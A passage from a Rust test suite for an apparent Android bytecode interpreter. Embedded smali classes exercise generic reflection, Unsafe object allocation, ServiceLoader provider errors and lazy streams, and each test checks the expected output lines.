    invoke-static {v0, v2}, Ltest/GenericQueries;->flag(Ljava/lang/StringBuilder;Z)V

    const-class v1, Ltest/Generic;
    invoke-virtual {v1}, Ljava/lang/Class;->getGenericSuperclass()Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1}, Ljava/lang/Class;->getGenericInterfaces()[Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->list(Ljava/lang/StringBuilder;[Ljava/lang/Object;)V
    # The class set has signatures too.
    const-class v2, Ljava/util/Set;
    invoke-virtual {v2}, Ljava/lang/Class;->getGenericInterfaces()[Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->list(Ljava/lang/StringBuilder;[Ljava/lang/Object;)V
    const-class v2, [[Ljava/lang/String;
    invoke-virtual {v2}, Ljava/lang/Class;->getTypeName()Ljava/lang/String;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    invoke-virtual {v1}, Ljava/lang/Class;->getDeclaredMethods()[Ljava/lang/reflect/Method;
    move-result-object v1
    aget-object v1, v1, v7
    invoke-virtual {v1}, Ljava/lang/reflect/Method;->getGenericParameterTypes()[Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->list(Ljava/lang/StringBuilder;[Ljava/lang/Object;)V
    invoke-virtual {v1}, Ljava/lang/reflect/Method;->getGenericReturnType()Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    check-cast v2, Ljava/lang/reflect/TypeVariable;
    invoke-interface {v2}, Ljava/lang/reflect/TypeVariable;->getGenericDeclaration()Ljava/lang/reflect/GenericDeclaration;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn generic_types_come_from_the_signatures() {
    let sources = [
        ("Generic.smali", GENERIC_SMALI),
        ("OwnType.smali", OWN_TYPE_SMALI),
        ("GenericQueries.smali", GENERIC_QUERIES_SMALI),
    ];
    let text = run_texts("Ltest/GenericQueries;", &sources);
    let expected = [
        "java.util.Set<java.lang.String>",
        "interface java.util.Set",
        "null",
        "[class java.lang.String]",
        "false",
        "false",
        "true",
        "0java.util.Map$Entry<? super T, ? extends int[][]>",
        "interface java.util.Map",
        "[]",
        "int[]",
        "[class java.lang.Number, java.lang.Comparable<T>]",
        "class test.Generic",
        "true",
        "java.util.ArrayList<T>",
        "[java.lang.Comparable<T[]>]",
        "[java.util.Collection<E>]",
        "java.lang.String[][]",
        "[java.util.List<?>, int]",
        "E",
        "abstract java.lang.Object test.Generic.pick(java.util.List,int)",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

/// Its class initialiser adds 10 to `made`, its constructor 1; the constructors set `base` and `held`.
const NO_CTOR_SMALI: &str = r".class public Ltest/NoCtor;
.super Ltest/NoCtorBase;

.field static made:I = 0x64
.field private final held:Ljava/lang/String;
.field size:J

.method static constructor <clinit>()V
    .registers 1
    sget v0, Ltest/NoCtor;->made:I
    add-int/lit8 v0, v0, 0xa
    sput v0, Ltest/NoCtor;->made:I
    return-void
.end method

.method public constructor <init>(Ljava/lang/String;)V
    .registers 3
    invoke-direct {p0}, Ltest/NoCtorBase;-><init>()V
    iput-object p1, p0, Ltest/NoCtor;->held:Ljava/lang/String;
    sget v0, Ltest/NoCtor;->made:I
    add-int/lit8 v0, v0, 0x1
    sput v0, Ltest/NoCtor;->made:I
    return-void
.end method

.method public toString()Ljava/lang/String;
    .registers 4
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    iget v1, p0, Ltest/NoCtorBase;->base:I
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    iget-object v1, p0, Ltest/NoCtor;->held:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget-wide v1, p0, Ltest/NoCtor;->size:J
    invoke-virtual {v0, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    sget v1, Ltest/NoCtor;->made:I
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";

const NO_CTOR_BASE_SMALI: &str = r".class public abstract Ltest/NoCtorBase;
.super Ljava/lang/Object;

.field base:I

.method public constructor <init>()V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    const/4 v0, 0x7
    iput v0, p0, Ltest/NoCtorBase;->base:I
    return-void
.end method
";

const UNSAFE_SMALI: &str = r#".class public Ltest/UseUnsafe;
.super Ljava/lang/Object;

.method static line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    .registers 3
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v0, "\n"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method static offset(Lsun/misc/Unsafe;Ljava/lang/Class;Ljava/lang/String;)J
    .registers 5
    invoke-virtual {p1, p2}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    invoke-virtual {p0, v0}, Lsun/misc/Unsafe;->objectFieldOffset(Ljava/lang/reflect/Field;)J
    move-result-wide v0
    return-wide v0
.end method

# What a class that cannot be instantiated gives.
.method static fail(Lsun/misc/Unsafe;Ljava/lang/Class;)Ljava/lang/Object;
    .registers 3
    :try
    invoke-virtual {p0, p1}, Lsun/misc/Unsafe;->allocateInstance(Ljava/lang/Class;)Ljava/lang/Object;
    move-result-object v0
    :end
    .catch Ljava/lang/InstantiationException; {:try .. :end} :caught
    return-object v0
    :caught
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 14
    const/4 v12, 0x0
    const/4 v11, 0x1
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    # As gson's UnsafeAllocator does.
    const-string v1, "sun.misc.Unsafe"
    invoke-static {v1}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v1
    const-string v2, "theUnsafe"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v2
    invoke-virtual {v2, v11}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v2, v12}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v2
    new-array v3, v11, [Ljava/lang/Class;
    const-class v4, Ljava/lang/Class;
    aput-object v4, v3, v12
    const-string v4, "allocateInstance"
    invoke-virtual {v1, v4, v3}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v3
    new-array v4, v11, [Ljava/lang/Object;
    const-class v5, Ltest/NoCtor;
    aput-object v5, v4, v12
    invoke-virtual {v3, v2, v4}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v3
    invoke-virtual {v3}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v4
    invoke-static {v0, v4}, Ltest/UseUnsafe;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-static {v0, v3}, Ltest/UseUnsafe;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    invoke-static {}, Lsun/misc/Unsafe;->getUnsafe()Lsun/misc/Unsafe;
    move-result-object v1
    if-eq v1, v2, :same
    const/4 v1, 0x0
    :same

    # A superclass field has one offset, and each field its own.
    const-class v5, Ltest/NoCtorBase;
    const-string v6, "base"
    invoke-static {v1, v5, v6}, Ltest/UseUnsafe;->offset(Lsun/misc/Unsafe;Ljava/lang/Class;Ljava/lang/String;)J
    move-result-wide v5
    const/4 v7, 0x5
    move-object v8, v3
    invoke-static {v1, v8, v5, v6, v7}, Ltest/UseUnsafe;->putInt(Lsun/misc/Unsafe;Ljava/lang/Object;JI)V
    const-class v5, Ltest/NoCtor;
    const-string v6, "held"
    invoke-static {v1, v5, v6}, Ltest/UseUnsafe;->offset(Lsun/misc/Unsafe;Ljava/lang/Class;Ljava/lang/String;)J
    move-result-wide v5
    const-string v7, "set"
    invoke-static {v1, v8, v5, v6, v7}, Ltest/UseUnsafe;->putObject(Lsun/misc/Unsafe;Ljava/lang/Object;JLjava/lang/Object;)V
    invoke-static {v0, v3}, Ltest/UseUnsafe;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    const-class v5, Ltest/NoCtorBase;
    invoke-static {v1, v5}, Ltest/UseUnsafe;->fail(Lsun/misc/Unsafe;Ljava/lang/Class;)Ljava/lang/Object;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/UseUnsafe;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    const-class v5, Ljava/lang/Runnable;
    invoke-static {v1, v5}, Ltest/UseUnsafe;->fail(Lsun/misc/Unsafe;Ljava/lang/Class;)Ljava/lang/Object;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/UseUnsafe;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    const-class v5, [I
    invoke-static {v1, v5}, Ltest/UseUnsafe;->fail(Lsun/misc/Unsafe;Ljava/lang/Class;)Ljava/lang/Object;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/UseUnsafe;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    # The second element of a long[].
    const/4 v5, 0x2
    new-array v5, v5, [J
    const-wide/16 v6, 0x2a
    aput-wide v6, v5, v11
    const-class v6, [J
    invoke-virtual {v1, v6}, Lsun/misc/Unsafe;->arrayBaseOffset(Ljava/lang/Class;)I
    move-result v7
    invoke-virtual {v1, v6}, Lsun/misc/Unsafe;->arrayIndexScale(Ljava/lang/Class;)I
    move-result v6
    add-int/2addr v6, v7
    int-to-long v6, v6
    invoke-virtual {v1, v5, v6, v7}, Lsun/misc/Unsafe;->getLong(Ljava/lang/Object;J)J
    move-result-wide v6
    invoke-virtual {v0, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method static putInt(Lsun/misc/Unsafe;Ljava/lang/Object;JI)V
    .registers 5
    invoke-virtual/range {p0 .. p4}, Lsun/misc/Unsafe;->putInt(Ljava/lang/Object;JI)V
    return-void
.end method

.method static putObject(Lsun/misc/Unsafe;Ljava/lang/Object;JLjava/lang/Object;)V
    .registers 5
    invoke-virtual/range {p0 .. p4}, Lsun/misc/Unsafe;->putObject(Ljava/lang/Object;JLjava/lang/Object;)V
    return-void
.end method
"#;

#[test]
fn unsafe_allocates_without_a_constructor() {
    let sources = [
        ("NoCtorBase.smali", NO_CTOR_BASE_SMALI),
        ("NoCtor.smali", NO_CTOR_SMALI),
        ("UseUnsafe.smali", UNSAFE_SMALI),
    ];
    let text = run_texts("Ltest/UseUnsafe;", &sources);
    let expected = [
        "class test.NoCtor",
        // `base`, `held`, `size`, and `made`: the class initialiser ran, no constructor did.
        "0null0110",
        "5set0110",
        "java.lang.Class<test.NoCtorBase> cannot be instantiated",
        "java.lang.Class<java.lang.Runnable> cannot be instantiated",
        "java.lang.Class<[I> cannot be instantiated",
        "42",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

/// `made` lists the providers whose constructors ran.
const SERVICE_SMALI: &str = r#".class public abstract Ltest/Service;
.super Ljava/lang/Object;

.field static made:Ljava/lang/String; = ""

.method public constructor <init>()V
    .registers 3
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    sget-object v0, Ltest/Service;->made:Ljava/lang/String;
    invoke-virtual {p0}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/Class;->getSimpleName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    sput-object v0, Ltest/Service;->made:Ljava/lang/String;
    return-void
.end method
"#;

const SERVICES_SMALI: &str = r#".class public Ltest/Services;
.super Ljava/lang/Object;

.method static line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    .registers 3
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v0, "\n"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

# For each provider: the constructors run before `next()`, then its class or the error and its cause.
.method static walk(Ljava/lang/StringBuilder;Ljava/util/ServiceLoader;)V
    .registers 5
    invoke-virtual {p1}, Ljava/util/ServiceLoader;->iterator()Ljava/util/Iterator;
    move-result-object v0
    :loop
    invoke-interface {v0}, Ljava/util/Iterator;->hasNext()Z
    move-result v1
    if-eqz v1, :done
    sget-object v1, Ltest/Service;->made:Ljava/lang/String;
    invoke-static {p0, v1}, Ltest/Services;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    :try
    invoke-interface {v0}, Ljava/util/Iterator;->next()Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Ltest/Service;
    :end
    .catch Ljava/util/ServiceConfigurationError; {:try .. :end} :caught
    invoke-virtual {v1}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v1
    invoke-static {p0, v1}, Ltest/Services;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    goto :loop
    :caught
    move-exception v1
    invoke-virtual {v1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v2
    invoke-static {p0, v2}, Ltest/Services;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1}, Ljava/lang/Throwable;->getCause()Ljava/lang/Throwable;
    move-result-object v2
    invoke-static {p0, v2}, Ltest/Services;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    goto :loop
    :done
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 5
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-class v1, Ltest/Service;
    invoke-virtual {v1}, Ljava/lang/Class;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v2
    invoke-static {v1, v2}, Ljava/util/ServiceLoader;->load(Ljava/lang/Class;Ljava/lang/ClassLoader;)Ljava/util/ServiceLoader;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/Services;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-static {v0, v2}, Ltest/Services;->walk(Ljava/lang/StringBuilder;Ljava/util/ServiceLoader;)V

    # The second time the providers are there already.
    invoke-virtual {v2}, Ljava/util/ServiceLoader;->iterator()Ljava/util/Iterator;
    move-result-object v3
    invoke-interface {v3}, Ljava/util/Iterator;->next()Ljava/lang/Object;
    invoke-interface {v3}, Ljava/util/Iterator;->next()Ljava/lang/Object;
    invoke-interface {v3}, Ljava/util/Iterator;->hasNext()Z
    move-result v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    sget-object v3, Ltest/Service;->made:Ljava/lang/String;
    invoke-static {v0, v3}, Ltest/Services;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    # A service with a bad file, one without a file, and a loader that does not see the APK.
    const-class v2, Ljava/lang/Runnable;
    invoke-static {v2}, Ljava/util/ServiceLoader;->load(Ljava/lang/Class;)Ljava/util/ServiceLoader;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/Services;->walk(Ljava/lang/StringBuilder;Ljava/util/ServiceLoader;)V
    const-class v2, Ltest/Services;
    invoke-static {v2}, Ljava/util/ServiceLoader;->load(Ljava/lang/Class;)Ljava/util/ServiceLoader;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/Services;->walk(Ljava/lang/StringBuilder;Ljava/util/ServiceLoader;)V
    invoke-static {v1}, Ljava/util/ServiceLoader;->loadInstalled(Ljava/lang/Class;)Ljava/util/ServiceLoader;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/Services;->walk(Ljava/lang/StringBuilder;Ljava/util/ServiceLoader;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn service_loader_makes_the_providers_the_apk_lists() {
    let provider = |name: &str, super_class: &str, access: &str, body: &str| {
        format!(
            ".class L{name};\n.super {super_class}\n.method {access} constructor <init>()V\n    \
             .registers 2\n    invoke-direct {{p0}}, {super_class}-><init>()V\n    {body}\n.end method\n"
        )
    };
    let service = "Ltest/Service;";
    let throwing = "const/4 v0, 0x0\n    throw v0";
    let sources = [
        ("Service.smali", SERVICE_SMALI.to_owned()),
        ("Services.smali", SERVICES_SMALI.to_owned()),
        (
            "A.smali",
            provider("test/A", service, "public", "return-void"),
        ),
        (
            "B.smali",
            provider("test/B", service, "public", "return-void"),
        ),
        (
            "Hidden.smali",
            provider("test/Hidden", service, "private", "return-void"),
        ),
        (
            "Throws.smali",
            provider("test/Throws", service, "public", throwing),
        ),
        (
            "Other.smali",
            provider("test/Other", "Ljava/lang/Object;", "public", "return-void"),
        ),
    ];
    let sources: Vec<(&str, &str)> = sources.iter().map(|(n, s)| (*n, s.as_str())).collect();
    let listed = "# providers\n\ntest.B # first\r\n  test.Missing\ntest.Other\ntest.Hidden\n\
                  test.Throws\ntest.B\n\ttest.A";
    let ctx = W13ApkCtx {
        pkg: "com.test.app".into(),
        raw_resources: HashMap::new(),
        apk_entries: HashMap::from([
            ("META-INF/services/test.Service".into(), listed.into()),
            (
                "META-INF/services/java.lang.Runnable".into(),
                b"test.A\ntwo words".to_vec(),
            ),
        ]),
    };
    let text = with_smali(&sources, |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/Services;", "run", "()Ljava/lang/String;");
        let req = SandboxRequest::new(base_req(run, vec![]));
        let rep = eval_sandbox_report(p, &lift, None, Some(&ctx), req);
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        wire_text(rep.response.value.as_ref().unwrap())
    })
    .expect("smali test ran");
    let apk = dexrs_vm::AppInstallPaths::new("com.test.app", 34).base_apk();
    let bad = format!(
        "java.lang.Runnable: jar:file:{apk}!/META-INF/services/java.lang.Runnable:2: \
         Illegal configuration-file syntax"
    );
    let expected = [
        "java.util.ServiceLoader[test.Service]",
        "",
        "class test.B",
        "B",
        "test.Service: Provider test.Missing not found",
        "java.lang.ClassNotFoundException: test.Missing",
        "B",
        "test.Service: test.Other not a subtype",
        "java.lang.ClassCastException: test.Service is not assignable from test.Other",
        "B",
        "test.Service: test.Hidden Unable to get public no-arg constructor",
        "java.lang.NoSuchMethodException: test.Hidden.<init> []",
        "B",
        "test.Service: Provider test.Throws could not be instantiated",
        "java.lang.NullPointerException",
        "BThrows",
        "class test.A",
        "falseBThrowsA",
        "BThrowsA",
        &bad,
        "null",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

/// A lambda for `StreamUse`: `log` lists the elements it got, and it matches `key`.
const STREAM_FN_SMALI: &str = r".class public final Ltest/StreamFn;
.super Ljava/lang/Object;
.implements Ljava/util/function/Predicate;
.implements Ljava/util/function/Function;
.implements Ljava/util/function/Consumer;
.implements Ljava/util/function/IntFunction;

.field static final log:Ljava/lang/StringBuilder;
.field final key:Ljava/lang/String;

.method static constructor <clinit>()V
    .registers 1
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    sput-object v0, Ltest/StreamFn;->log:Ljava/lang/StringBuilder;
    return-void
.end method

.method public constructor <init>(Ljava/lang/String;)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Ltest/StreamFn;->key:Ljava/lang/String;
    return-void
.end method

.method public accept(Ljava/lang/Object;)V
    .registers 3
    sget-object v0, Ltest/StreamFn;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public test(Ljava/lang/Object;)Z
    .registers 3
    invoke-virtual {p0, p1}, Ltest/StreamFn;->accept(Ljava/lang/Object;)V
    iget-object v0, p0, Ltest/StreamFn;->key:Ljava/lang/String;
    invoke-virtual {v0, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v0
    return v0
.end method

.method public apply(Ljava/lang/Object;)Ljava/lang/Object;
    .registers 3
    check-cast p1, Ljava/lang/String;
    invoke-virtual {p1}, Ljava/lang/String;->toUpperCase()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {p0, v0}, Ltest/StreamFn;->accept(Ljava/lang/Object;)V
    return-object v0
.end method

.method public apply(I)Ljava/lang/Object;
    .registers 3
    new-array v0, p1, [Ljava/lang/String;
    return-object v0
.end method
";

const STREAM_USE_SMALI: &str = r#".class public Ltest/StreamUse;
.super Ljava/lang/Object;

.method static line(Ljava/lang/Object;)V
    .registers 3
    sget-object v0, Ltest/StreamFn;->log:Ljava/lang/StringBuilder;
    const-string v1, " "
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v1, "\n"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method static line(Z)V
    .registers 2
    invoke-static {p0}, Ljava/lang/String;->valueOf(Z)Ljava/lang/String;
    move-result-object v0
    invoke-static {v0}, Ltest/StreamUse;->line(Ljava/lang/Object;)V
    return-void
.end method

.method static f(Ljava/lang/String;)Ltest/StreamFn;
    .registers 2
    new-instance v0, Ltest/StreamFn;
    invoke-direct {v0, p0}, Ltest/StreamFn;-><init>(Ljava/lang/String;)V
    return-object v0
.end method

.method static two([Ljava/lang/Object;)Ljava/util/stream/Stream;
    .registers 3
    invoke-static {p0}, Ljava/util/Arrays;->stream([Ljava/lang/Object;)Ljava/util/stream/Stream;
    move-result-object v0
    const-wide/16 v1, 0x2
    invoke-interface {v0, v1, v2}, Ljava/util/stream/Stream;->limit(J)Ljava/util/stream/Stream;
    move-result-object v0
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 8
    const-string v0, "a,b,c"
    const-string v1, ","
    invoke-virtual {v0, v1}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;
    move-result-object v0
    const-string v1, "a"
    invoke-static {v1}, Ltest/StreamUse;->f(Ljava/lang/String;)Ltest/StreamFn;
    move-result-object v1
    const-string v2, "c"
    invoke-static {v2}, Ltest/StreamUse;->f(Ljava/lang/String;)Ltest/StreamFn;
    move-result-object v2

    # The limit ends the first one, the match the second.
    invoke-static {v0}, Ltest/StreamUse;->two([Ljava/lang/Object;)Ljava/util/stream/Stream;
    move-result-object v3
    invoke-interface {v3, v2}, Ljava/util/stream/Stream;->anyMatch(Ljava/util/function/Predicate;)Z
    move-result v4
    invoke-static {v4}, Ltest/StreamUse;->line(Z)V
    invoke-static {v0}, Ltest/StreamUse;->two([Ljava/lang/Object;)Ljava/util/stream/Stream;
    move-result-object v4
    invoke-interface {v4, v1}, Ljava/util/stream/Stream;->anyMatch(Ljava/util/function/Predicate;)Z
    move-result v4
    invoke-static {v4}, Ltest/StreamUse;->line(Z)V
    invoke-static {v0}, Ltest/StreamUse;->two([Ljava/lang/Object;)Ljava/util/stream/Stream;
    move-result-object v4
    invoke-interface {v4, v1}, Ljava/util/stream/Stream;->allMatch(Ljava/util/function/Predicate;)Z
    move-result v4
    invoke-static {v4}, Ltest/StreamUse;->line(Z)V

    # A stream works once.
    :try
    invoke-interface {v3}, Ljava/util/stream/Stream;->count()J
    :end
    .catch Ljava/lang/IllegalStateException; {:try .. :end} :used
    goto :after
    :used
    move-exception v3
    invoke-virtual {v3}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v3
    invoke-static {v3}, Ltest/StreamUse;->line(Ljava/lang/Object;)V
    :after

    # A list: each element goes through `filter` and `map` before the next one is read.
    new-instance v3, Ljava/util/ArrayList;
    invoke-static {v0}, Ljava/util/Arrays;->asList([Ljava/lang/Object;)Ljava/util/List;
    move-result-object v4
    invoke-direct {v3, v4}, Ljava/util/ArrayList;-><init>(Ljava/util/Collection;)V
    invoke-interface {v3, v4}, Ljava/util/List;->addAll(Ljava/util/Collection;)Z
    invoke-interface {v3}, Ljava/util/List;->stream()Ljava/util/stream/Stream;
    move-result-object v4
    invoke-interface {v4, v1}, Ljava/util/stream/Stream;->filter(Ljava/util/function/Predicate;)Ljava/util/stream/Stream;
    move-result-object v4
    invoke-interface {v4, v1}, Ljava/util/stream/Stream;->map(Ljava/util/function/Function;)Ljava/util/stream/Stream;
    move-result-object v4
    invoke-interface {v4, v1}, Ljava/util/stream/Stream;->toArray(Ljava/util/function/IntFunction;)[Ljava/lang/Object;
    move-result-object v4
    check-cast v4, [Ljava/lang/String;
    invoke-static {v4}, Ljava/util/Arrays;->toString([Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v4
    invoke-static {v4}, Ltest/StreamUse;->line(Ljava/lang/Object;)V

    # The rest of a range, an unmodifiable view into a set, and the first match.
    const/4 v4, 0x1
    const/4 v5, 0x3
    invoke-static {v0, v4, v5}, Ljava/util/Arrays;->stream([Ljava/lang/Object;II)Ljava/util/stream/Stream;
    move-result-object v4
    invoke-interface {v4, v1}, Ljava/util/stream/Stream;->forEach(Ljava/util/function/Consumer;)V
    invoke-static {v3}, Ljava/util/Collections;->unmodifiableCollection(Ljava/util/Collection;)Ljava/util/Collection;
    move-result-object v4
    invoke-interface {v4}, Ljava/util/Collection;->stream()Ljava/util/stream/Stream;
    move-result-object v4
    invoke-static {}, Ljava/util/stream/Collectors;->toSet()Ljava/util/stream/Collector;
    move-result-object v5
    invoke-interface {v4, v5}, Ljava/util/stream/Stream;->collect(Ljava/util/stream/Collector;)Ljava/lang/Object;
    move-result-object v4
    invoke-static {v4}, Ltest/StreamUse;->line(Ljava/lang/Object;)V
    invoke-interface {v3}, Ljava/util/List;->stream()Ljava/util/stream/Stream;
    move-result-object v4
    invoke-interface {v4, v2}, Ljava/util/stream/Stream;->filter(Ljava/util/function/Predicate;)Ljava/util/stream/Stream;
    move-result-object v4
    invoke-interface {v4}, Ljava/util/stream/Stream;->findFirst()Ljava/util/Optional;
    move-result-object v4
    invoke-static {v4}, Ltest/StreamUse;->line(Ljava/lang/Object;)V

    sget-object v0, Ltest/StreamFn;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn streams_are_lazy_and_stop_early() {
    let sources = [
        ("StreamFn.smali", STREAM_FN_SMALI),
        ("StreamUse.smali", STREAM_USE_SMALI),
    ];
    let text = run_texts("Ltest/StreamUse;", &sources);
    let expected = [
        "ab false",
        "a true",
        "ab false",
        " stream has already been operated upon or closed",
        "aAbcaAbc [A, A]",
        "bc [a, b, c]",
        "abc Optional[c]",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

const SYSTEM_RESOURCES_SMALI: &str = r#"
.class public Ltest/SystemRes;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 5
    # The app's own default locale is not the system's.
    invoke-static {}, Ljava/util/Locale;->getDefault()Ljava/util/Locale;
    move-result-object v0
    sget-object v1, Ljava/util/Locale;->JAPANESE:Ljava/util/Locale;
    invoke-static {v1}, Ljava/util/Locale;->setDefault(Ljava/util/Locale;)V

    invoke-static {}, Landroid/content/res/Resources;->getSystem()Landroid/content/res/Resources;
    move-result-object v1
    invoke-virtual {v1}, Landroid/content/res/Resources;->getConfiguration()Landroid/content/res/Configuration;
    move-result-object v2
    invoke-virtual {v2}, Landroid/content/res/Configuration;->getLocales()Landroid/os/LocaleList;
    move-result-object v3
    const/4 v4, 0x0
    invoke-virtual {v3, v4}, Landroid/os/LocaleList;->get(I)Ljava/util/Locale;
    move-result-object v3
    invoke-virtual {v3, v0}, Ljava/util/Locale;->equals(Ljava/lang/Object;)Z
    move-result v4
    if-eqz v4, :other
    iget-object v2, v2, Landroid/content/res/Configuration;->locale:Ljava/util/Locale;
    invoke-virtual {v2, v0}, Ljava/util/Locale;->equals(Ljava/lang/Object;)Z
    move-result v4
    if-eqz v4, :other

    # One object for the whole process.
    invoke-static {}, Landroid/content/res/Resources;->getSystem()Landroid/content/res/Resources;
    move-result-object v2
